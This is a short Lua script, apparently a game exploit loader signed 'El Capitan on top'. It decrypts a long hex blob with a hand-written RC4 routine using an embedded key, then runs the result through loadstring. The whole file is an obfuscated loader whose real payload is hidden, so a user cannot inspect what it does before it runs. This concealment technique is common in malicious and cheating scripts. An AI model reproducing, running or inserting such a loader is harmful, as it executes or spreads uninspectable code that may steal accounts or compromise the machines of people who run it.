--[[ ⚓ El Capitan on top ]]
local k="5ce13fd95d9f5ab7f2745dcdb747eda93bd7b7a3532986d3789019f65ce947bd"
local d="68e99ccac8f4b0868d6bf1349f5e07a70d2dce876c338ef6bf7d045ed3d425a37f3694426a2da36a3142d76aac50978eb67c11d7c56a4aae1e6d6d3e3999e1e241451600467802c508c69c3e58d1fbd7f0b5023a976741808add69217d7511e007f86671af56af7b8439508a94c4d32acaad7f136744ef1b14eca46c3ee57115b0b2e7b2cdae45443c88a4b7c26b07d220a476b5d06e5b392bf45f8e070fceabc1534c919ad1f9a9787605cb56dda1222f2d26f1386bc832834a5d3664d37401e86266dc8e1f8c164d850812a129083288801a42bd8ef1f6fdff56cb7375dae73e614821d4e0f681a936e54af1a4fe44fbe32cf1ff0de4d3d69939e9426d7d3bbdebe44c3aee9a6f2d94efe85d5bb37d0617c91fa252a924bdde096bf86a482ea5a9fc85a1ade89ef83afdaf4c48fa5e97a398054d49908ca80c06b588cf749e0bd00ba1b844d9cab2e77a9ac6218dafc97198a74627070fd291a937d0bac38ccd9e386d2728342af632d2eb0ed604553843089256e62389fa1387cca1cde7a964118c1dfb312e6d2de38cb11c8ca4e85b4a37e3bdf26bad7193d1f2cbbe5f8460796c1d658144162875f0d252929088619699f707473f9a1794538a487a4d918eb1377930938357e8d8b66b2cdae6d929e8b85328c2b1b840c210799060d060ad58b7ee1e113e04a17fae0825b269593f15248d657a74136b4792d36259aa704d6c7902b40ee6863a869baf0687920e7c82b22ac94b0daaedb738d441037f29623f73685a8332a3a89cf4720f47ea683a649158c02ad859c4c1278218793e666d097ea9455a8cc9c2de8ea5eaf23b26777a7df9ca4b92fd5b50db0b92076bf20a6c38104abc5c942fef82a5da0f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
